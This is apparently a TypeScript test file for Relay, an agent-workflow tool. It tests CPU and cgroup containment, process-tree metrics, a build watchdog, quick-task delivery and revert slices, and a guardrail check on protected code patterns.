    expect(Cgroup.open(join(fs, 'parent'), checkBudget(BUDGET), fs)).toBeNull();
    expect(readdirSync(outside).some((name) => name.startsWith('relay-'))).toBe(false);
  });

  test('by default only a root under /sys/fs/cgroup is taken', () => {
    delegate(dir);
    expect(Cgroup.open(dir, checkBudget(BUDGET))).toBeNull();
    expect(contain('sh', [], {}, BUDGET, { ...LINUX, env: { RELAY_CGROUP_ROOT: dir } }).cgroup).toBeNull();
  });
});

const realLinux = process.platform === 'linux' && systemBinary('taskset') !== null && systemBinary('nice') !== null;

test.skipIf(!realLinux)('a real command runs pinned, niced and hinted, without a shell around the wrapper', async () => {
  vi.stubEnv('RELAY_CONTAINMENT', '');
  const cpu = allowedCpus()?.[0] ?? 0;
  const result = await runCommand({
    command: 'grep Cpus_allowed_list /proc/self/status; cut -d" " -f19 /proc/self/stat; echo "workers=$VITEST_MAX_WORKERS"',
    cwd: dir, budget: { ...BUDGET, cpuCores: 1, cpuSet: String(cpu), nice: 7 }, leaseWaitMs: 12,
  });
  expect(result.passed).toBe(true);
  expect(result.output).toMatch(new RegExp(`Cpus_allowed_list:\\s+${cpu}\\n`));
  // `nice -n 7` is relative to this process's niceness (5 under a live 'test' lease), capped at 19.
  expect(result.output).toMatch(new RegExp(`^${Math.min(19, getPriority() + 7)}$`, 'm'));
  expect(result.output).toContain('workers=1');
  expect(result.telemetry).toMatchObject({ leaseWaitMs: 12, cpuBudget: 1 });
});
});

describe('outcomes', () => {
test('a prerequisite pauses a separate Quick queue once, and retry starts fresh membership for both origins', () => {
  const conn = testProject();
  seedPrimaryLead(conn, 'lead', { model: 'opus' });
  const ids = ['root', 'other', 'child', 'leaf'];
  for (const id of ids) addSlice(conn, id);
  conn.db.exec(`UPDATE slices SET milestone_id = NULL, queued_by_session_id = 'lead' WHERE id <> 'root';
    INSERT INTO slice_dependencies VALUES ('child','root'), ('child','other'), ('leaf','child')`);
  const batches = () => conn.prepare('SELECT DISTINCT batch_id FROM slices WHERE batch_id IS NOT NULL').all();
  const hold = (sliceId: string, at: number) => {
    writeMove(conn, { sliceId, event: 'hold', at, hold: { code: 'needs_decision', reason: 'Choose a target' } });
    recordOutcome(conn, sliceId, 'held', at);
  };
  conn.transaction(() => joinBatches(conn, ids, 1, 'queued'));
  const initial = batches();
  expect(initial).toHaveLength(2);
  conn.transaction(() => {
    hold('root', 2);
    hold('other', 3);
  });
  conn.transaction(() => recordOutcome(conn, 'root', 'held', 3));
  expect(batches()).toEqual([]);
  expect(conn.prepare('SELECT kind FROM domain_events').all()).toEqual([{ kind: 'batch.completed' }]);
  expect(conn.prepare('SELECT body FROM agent_mail').get()?.body).toContain('0 done, 3 held, 0 put back');
  const retry = (sliceId: string, at: number) => conn.transaction(() => {
    writeMove(conn, { sliceId, at, event: 'retry' });
    joinBatches(conn, [sliceId], at, 'resume');
  });
  retry('other', 4);
  conn.transaction(() => hold('other', 5));
  expect(conn.prepare('SELECT kind FROM domain_events').all()).toEqual([{ kind: 'batch.completed' }]);
  expect(conn.prepare('SELECT body FROM agent_mail').all()).toHaveLength(1);

  retry('other', 6);
  retry('root', 7);
  expect(conn.prepare('SELECT id FROM slices WHERE batch_id IS NOT NULL').all()).toHaveLength(ids.length);
  const resumed = batches();
  expect(resumed).toHaveLength(2);
  for (const batch of initial) expect(resumed).not.toContainEqual(batch);
  conn.db.close();
});

test('a Quick batch freezes every hold and its reason in the blob before the slices change', ({ onTestFinished }) => {
  const { conn, blobs, remove } = testEngine({}, undefined, undefined, undefined, testProject);
  onTestFinished(remove);
  const ids = Array.from({ length: 12 }, (_, i) => `task-${i}`);
  for (const id of ids) addSlice(conn, id);
  conn.db.exec('UPDATE slices SET milestone_id = NULL');
  conn.transaction(() => {
    joinBatches(conn, ids, 1, 'queued');
    for (const sliceId of ids) {
      writeMove(conn, { sliceId, event: 'hold', at: 2, hold: { code: 'needs_decision', reason: `Decision for ${sliceId} ${'x'.repeat(260)}` } });
      recordOutcome(conn, sliceId, 'held', 2, blobs);
    }
  });
  conn.db.exec("UPDATE slices SET hold_message = 'Changed'");
  const rows = conn.prepare('SELECT body_hash FROM agent_mail').all();
  expect(rows).toHaveLength(1);
  const summary = blobs.read(String(rows[0]!.body_hash));
  for (const id of ids) expect(summary).toContain(`Slice ${id} (${id}): Decision for ${id} `);
});
});

describe('machine-need', () => {
const dirs: string[] = [];
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

test('the machine a job needs comes from the saved Machine setup systems, and no systems means anywhere', () => {
  const dir = mkdtempSync(join(tmpdir(), 'relay-need-'));
  dirs.push(dir);
  const conn = openProjectDatabase(join(dir, 'project.db'), () => 1);
  expect(needOf(conn)).toBeUndefined();
  conn.transaction(() => writeSetup(conn, { machine: { command: 'make tools', path: [], os: ['linux', 'darwin'] } }));
  expect(needOf(conn)).toEqual({ os: ['linux', 'darwin'] });
  conn.transaction(() => writeSetup(conn, { machine: { command: 'make tools', path: [], os: [] } }));
  expect(needOf(conn)).toBeUndefined();
});
});

describe('proc-metrics', () => {
// Process-tree telemetry: only the child's own tree, bounded per tick, null-safe off Linux.

let root: string;
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'proc-'));
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

/** A fake `/proc/<pid>` with CPU ticks (utime, stime, cutime, cstime), resident memory and children. */
function proc(pid: number, ticks: [number, number, number, number], rssKb: number, children: number[] = []): void {
  const base = join(root, String(pid));
  mkdirSync(join(base, 'task', String(pid)), { recursive: true });
  // Fields 3–13 (state … cmajflt), then utime, stime, cutime, cstime; the name has a space and a ')' to parse past.
  writeFileSync(join(base, 'stat'), `${pid} (my (cmd) x) S 1 1 1 0 -1 0 0 0 0 0 ${ticks.join(' ')} 20 0 1 0 0 0 0`);
  writeFileSync(join(base, 'status'), `Name:\tcmd\nVmRSS:\t   ${rssKb} kB\nThreads:\t1\n`);
  writeFileSync(join(base, 'task', String(pid), 'children'), children.length ? `${children.join(' ')} ` : '');
}

test('sums the tree under the child, its reaped children\'s time included, and nothing outside it', async () => {
  proc(100, [10, 5, 3, 2], 1024, [101, 102]);
  proc(101, [1, 1, 0, 0], 2048, [103]);
  proc(102, [2, 0, 0, 0], 512);
  proc(103, [0, 1, 0, 0], 512);
  proc(999, [500, 500, 0, 0], 99999); // another process on the host
  expect(await sampleTree(root, 100)).toEqual({ cpuTicks: 25, rssKb: 4096, procs: 4 });
  expect(await sampleTree(root, 101)).toEqual({ cpuTicks: 3, rssKb: 2560, procs: 2 });
});

test('reads at most maxPids processes a tick, and a child that is gone reads as null', async () => {
  proc(1, [1, 0, 0, 0], 1, [2, 3, 4, 5]);
  for (const pid of [2, 3, 4, 5]) proc(pid, [1, 0, 0, 0], 1, [pid * 10]);
  expect((await sampleTree(root, 1, 3))?.procs).toBe(3);
  expect(await sampleTree(root, 4242)).toBeNull();
  proc(7, [1, 0, 0, 0], 1, [7, 7]); // a cycle in a corrupt tree still ends
  expect((await sampleTree(root, 7))?.procs).toBe(1);
});

test('the sampler keeps peaks and the host load before and at its peak', async () => {
  proc(50, [100, 50, 0, 0], 10 * 1024, [51]);
  proc(51, [50, 0, 0, 0], 20 * 1024);
  const loads = [0.5, 2.25, 1];
  const sampler = new ProcSampler(50, { procRoot: root, platform: 'linux', load: () => loads.shift() ?? 1, intervalMs: 60_000 });
  // The constructor's own tick is the one sample; stop() awaits it, so no timer wait is needed.
  expect(await sampler.stop()).toEqual({ cpuMs: 2000, peakRssMb: 30, peakProcs: 2, hostLoadBefore: 0.5, hostLoadPeak: 2.25 });
});

test('off Linux, or with no child, every figure is null', async () => {
  expect(await new ProcSampler(50, { procRoot: root, platform: 'darwin' }).stop()).toEqual(NO_METRICS);
  expect(await new ProcSampler(undefined, { procRoot: root, platform: 'linux' }).stop()).toEqual(NO_METRICS);
});

test.skipIf(process.platform !== 'linux')('a real child\'s tree is measured from /proc', async () => {
  // A shell with a child of its own, saying so once both run, and alive until killed.
  const child = spawn('sh', ['-c', 'sleep 30 & echo ready; wait'], { detached: true, stdio: ['ignore', 'pipe', 'ignore'] });
  const exited = once(child, 'exit');
  let metrics;
  try {
    await once(child.stdout, 'data');
    // The constructor's own tick samples the tree, and stop() awaits it.
    metrics = await new ProcSampler(child.pid, { intervalMs: 60_000 }).stop();
  } finally {
    process.kill(-(child.pid as number), 'SIGKILL');
    await exited;
  }
  expect(metrics.peakProcs).toBeGreaterThanOrEqual(2);
  expect(metrics.peakRssMb).toBeGreaterThanOrEqual(0);
  expect(metrics.cpuMs).toBeGreaterThanOrEqual(0);
  expect(metrics.hostLoadBefore).not.toBeNull();
  expect(metrics.hostLoadPeak).toBeGreaterThanOrEqual(metrics.hostLoadBefore ?? 0);
});
});

describe('watchdog', () => {
/** A feature slice whose build hangs, so only the watchdog can end it. */
function hungBuild(cap?: number): { conn: ReturnType<typeof testProject>; clock: ReturnType<typeof testClock>; runner: ReturnType<typeof testRunner>; settled: Promise<unknown>; beat: () => void } {
  const conn = testProject();
  const clock = testClock();
  const { adapters, contexts } = scriptedAdapters({ build: ['hang'] });
  const runner = testRunner(conn, adapters, clock);
  addSlice(conn, 's1');
  runner.start('s1', workflow('feature', {}, { build: cap === undefined ? {} : { timeout_ms: cap } }));
  const settled = runner.advance('s1');
  return { conn, clock, runner, settled, beat: () => contexts[0]?.heartbeat() };
}

/** One sweep through the query-counting harness: the running set, their deadlines and the reap. */
async function sweep(conn: ReturnType<typeof testProject>, now: number): Promise<ReturnType<typeof sweepStaleDispatches>> {
  const budget = { maxQueries: 4, allowScans: { json_each: 'walks only the dispatch ids the sweep itself passed in' } };
  return withinBudget(conn.db, budget, (db) => sweepStaleDispatches(plainConnection(db), now));
}

test('a long build that keeps beating past the former hour cap is never reaped', async () => {
  const { conn, clock, beat } = hungBuild();
  for (let minute = 15; minute <= 90; minute += 15) {
    clock.add(15 * MINUTE);
    beat();
    expect(await sweep(conn, clock.now()), `minute ${minute}`).toEqual([]);
  }
  expect(conn.prepare('SELECT count(*) AS n FROM step_dispatches WHERE ended_at IS NULL').get()).toEqual({ n: 1 });
});

test.each([
  { name: 'a build silent for its idle timeout', beatEvery: null, after: 20 * MINUTE, reason: 'idle_timeout' },
  { name: 'a beating build past its wall timeout', beatEvery: 5 * MINUTE, after: 60 * MINUTE, reason: 'wall_timeout' },
])('$name is reaped, aborted and retried', async ({ beatEvery, after, reason }) => {
  const { conn, clock, runner, settled, beat } = hungBuild(reason === 'wall_timeout' ? after : undefined);
  for (let elapsed = 0; elapsed < after; elapsed += beatEvery ?? after) {
    expect(await sweep(conn, clock.now())).toEqual([]);
    clock.add(beatEvery ?? after);
    if (beatEvery) beat();
  }

  const reaped = await sweep(conn, clock.now());
  expect(reaped).toMatchObject([{ reason }]);
  for (const dispatch of reaped) runner.abort(dispatch.id, dispatch.reason);
  await settled;

  expect(conn.prepare("SELECT outcome FROM step_dispatches WHERE step_name = 'build'").all()).toEqual([{ outcome: 'timed_out' }]);
  expect(sliceRow(conn, 's1')).toMatchObject({ state: 'active', step: 'build', hold: null });
  expect(runtimeRow(conn, 's1')).toMatchObject({ next_retry_at: expect.any(Number) });
});
});

describe('delivery-target', () => {
function quickProject(mode: string) {
  const conn = testProject();
  conn.db.exec(`UPDATE project_settings SET delivery_mode = '${mode}' WHERE id = 1`);
  addSlice(conn, 's1');
  addSlice(conn, 'quick');
  conn.prepare("UPDATE slices SET milestone_id = NULL, spec_markdown = 'Stop the header wrapping' WHERE id = 'quick'").run();
  return conn;
}

test.each([
  ['direct', 'direct', 'direct', false],
  ['pull_request', 'pull_request', 'pull_request', false],
  ['milestone_branch', 'milestone_branch', 'pull_request', true],
])('%s delivery: a milestone slice goes %s, a quick task %s', (mode, planned, quick, standsIn) => {
  const conn = quickProject(mode);
  expect(readSliceDelivery(conn, 's1')).toMatchObject({ intent: null, target: { mode: planned }, standsInForBranch: false });
  expect(readSliceDelivery(conn, 'quick')).toMatchObject({ intent: 'Stop the header wrapping', target: { mode: quick }, standsInForBranch: standsIn });
});

test('a quick task is built, repaired and reviewed with no decisions, plan tasks or acceptance checks', () => {
  const conn = quickProject('direct');
  // The built-in briefs are craft advice of their own; only Relay's wording is under test.
  const steps = workflow('feature').steps.map((step) => ({ ...step, brief: undefined }));
  const ask = (name: string): string => stepTask(
    { conn, blobs: new BlobStore(tmpdir()) },
    { sliceId: 'quick', runId: 'none', step: steps.find((step) => step.step_name === name), decisions: [] } as unknown as StepContext,
    name !== 'review',
  );
  for (const name of ['build', 'repair']) {
    expect(ask(name)).toMatch(/Relay commits and checks what you leave\.$/);
    expect(ask(name)).not.toContain('task_done');
  }
  expect(ask('review')).toContain('against the task\'s intent');
  expect(ask('review')).not.toMatch(/decisions|acceptance check/);
});
});

describe('revert', () => {
const QUICK = '00000000-0000-4000-8000-000000000001';

test('reverting a landed quick task adds another quick task, in no milestone, naming what it landed', () => {
  const conn = testProject();
  new RoadmapStore(conn, () => 1).createQuickTask({ id: QUICK, title: 'Fix the button', intent: 'Fix it' });
  conn.prepare(`UPDATE slices SET state = 'completed', landed_from = 'aaa', landed_to = 'bbb', landed_paths_json = '["web/button.tsx"]' WHERE id = ?`).run(QUICK);

  const id = addRevertSlice(conn, () => 2, QUICK);

  const revert = conn.prepare(`SELECT milestone_id AS milestone, title, slice_kind AS kind, workflow_slug AS workflow, state,
    lanes_json AS lanes, spec_markdown AS spec FROM slices WHERE id = ?`).get(id) as { spec: string };
  expect(revert).toMatchObject({ milestone: null, title: 'Revert: Fix the button', kind: 'revert', workflow: 'quick', state: 'planned', lanes: '["web/button.tsx"]' });
  expect(revert.spec).toContain('aaa..bbb');
  expect(conn.prepare('SELECT count(*) AS n FROM milestones').get()).toEqual({ n: 1 });
  conn.db.close();
});
});

describe('guard-service', () => {
test('guard-service-entry reports pinned violations and checks the checkout only for the materialized candidate', async ({ onTestFinished }) => {
  const { repo, cleanup } = tempRepo();
  const conn = testProject();
  onTestFinished(cleanup);
  onTestFinished(() => conn.db.close());
  const from = commit(repo, { 'src/db/store': '' });
  const to = commit(repo, { 'client': '\nconnect(db)' });
  const owner = { id: 'db', job: 'Storage', paths: ['src/db/store'], protectedPatterns: ['connect('], pureRoots: [] };
  new OwnersStore(conn).saveApproved(0, from, [owner], new Map([['db', new Map([['connect(', 0]])]]));
  renameSync(join(repo, 'src'), join(repo, 'moved'));
  symlinkSync('moved', join(repo, 'src'));
  const candidate = { from, to, signal: new AbortController().signal, now: () => Date.UTC(2028, 1, 29) };
  const result = await checkGuardrails(conn, repo, { ...candidate, materialized: false });
  expect(result).toMatchObject({
    passed: false, failureKind: 'tests_failed', basis: { from, to, ownerRev: 1, utcDay: '2028-02-29' },
    findings: [{ rule: 'outside', path: 'client', line: 2, pattern: 'connect(', paths: owner.paths }],
    summary: expect.stringMatching(/outside.*client:2.*Storage.*src\/db\/store/),
  });
  expect(await checkGuardrails(conn, repo, { ...candidate, materialized: true })).toMatchObject({
    findings: [{ rule: 'owner', path: 'src/db/store' }, { rule: 'outside' }],
  });
});

test('guard-service-entry refuses incomplete evidence and deadlines but propagates interruption', async ({ onTestFinished }) => {
  const { repo, cleanup } = tempRepo();
  const conn = testProject();
  onTestFinished(cleanup);
  onTestFinished(() => conn.db.close());
  const from = sh(repo, 'rev-parse', 'HEAD');
  const controller = new AbortController();
  const candidate = { from, to: from, signal: controller.signal, materialized: true };
  const incomplete = { passed: false, failureKind: 'did_not_run' };
  expect(await checkGuardrails(conn, repo, { ...candidate, to: 'HEAD' })).toMatchObject(incomplete);
  vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
  onTestFinished(() => void vi.useRealTimers());
  const silent = checkGuardrails(conn, repo, candidate);
  vi.advanceTimersByTime(60_000);
  expect(await silent).toMatchObject({ ...incomplete, summary: expect.stringContaining('Timed out') });
  const changed = { ...candidate, to: commit(repo, { one: 'first', two: 'second' }) };
  const betweenFiles = vi.spyOn(scheduler, 'yield');
  onTestFinished(() => betweenFiles.mockRestore());
  betweenFiles.mockImplementationOnce(async () => void vi.advanceTimersByTime(60_000));
  expect(await checkGuardrails(conn, repo, changed)).toMatchObject({ ...incomplete, summary: expect.stringContaining('Timed out') });

  betweenFiles.mockImplementationOnce(async () => controller.abort(new Error('Stopped during comparison')));
  await expect(checkGuardrails(conn, repo, changed)).rejects.toThrow('Stopped during comparison');

  const setup = new AbortController();
  const pending = checkGuardrails(conn, repo, { ...candidate, signal: setup.signal });
  setup.abort(new Error('Stopped'));
  await expect(pending).rejects.toBe(setup.signal.reason);
});

test('more than 1,024 violations are a normal failure listing the first 1,024 and counting the rest', async ({ onTestFinished }) => {
  const { repo, cleanup } = tempRepo();
  const conn = testProject();
  onTestFinished(cleanup);
  onTestFinished(() => conn.db.close());
  const from = commit(repo, { 'db/store': '' });
  const owner = { id: 'db', job: 'Storage', paths: ['db/'], protectedPatterns: ['connect('], pureRoots: [] };
  new OwnersStore(conn).saveApproved(0, from, [owner], new Map([['db', new Map([['connect(', 0]])]]));
  const to = commit(repo, { client: 'connect(a);\n'.repeat(1_030) });
  const result = await checkGuardrails(conn, repo, { from, to, materialized: true, signal: new AbortController().signal });
  expect(result).toMatchObject({ passed: false, failureKind: 'tests_failed', omitted: 6,
    summary: expect.stringContaining('(+1029 more)') });
  expect('findings' in result && result.findings).toHaveLength(1024);
});
});
